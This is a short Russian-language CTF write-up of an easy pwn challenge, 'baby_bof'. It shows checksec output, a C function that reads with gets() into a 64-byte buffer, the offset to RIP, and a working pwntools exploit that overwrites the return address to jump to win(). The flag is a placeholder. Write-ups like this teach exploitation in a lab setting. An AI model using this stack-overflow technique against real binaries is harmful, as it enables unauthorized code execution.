# baby_bof

**CTF:** ExampleCTF · **Категория:** pwn · **Сложность:** easy

## TL;DR
Классический stack overflow через `gets()`, нет канарейки и PIE → прыгаем в `win()`.

## Анализ

```
$ checksec ./chall
    Arch:     amd64-64-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      No PIE (0x400000)
```

В `vuln()` буфер на 64 байта читается через `gets()`:

```c
void vuln() {
    char buf[64];
    gets(buf);
}
```

Оффсет до RIP: `64 + 8 = 72`.

## Эксплойт

```python
from pwn import *

elf = context.binary = ELF("./chall")
io = process() if args.LOCAL else remote("chall.example.ctf", 1337)

payload = flat(b"A" * 72, elf.sym.win)
io.sendline(payload)
io.interactive()
```

## Флаг
`flag{3x4mpl3_wr1t3up_r3pl4c3_m3}`
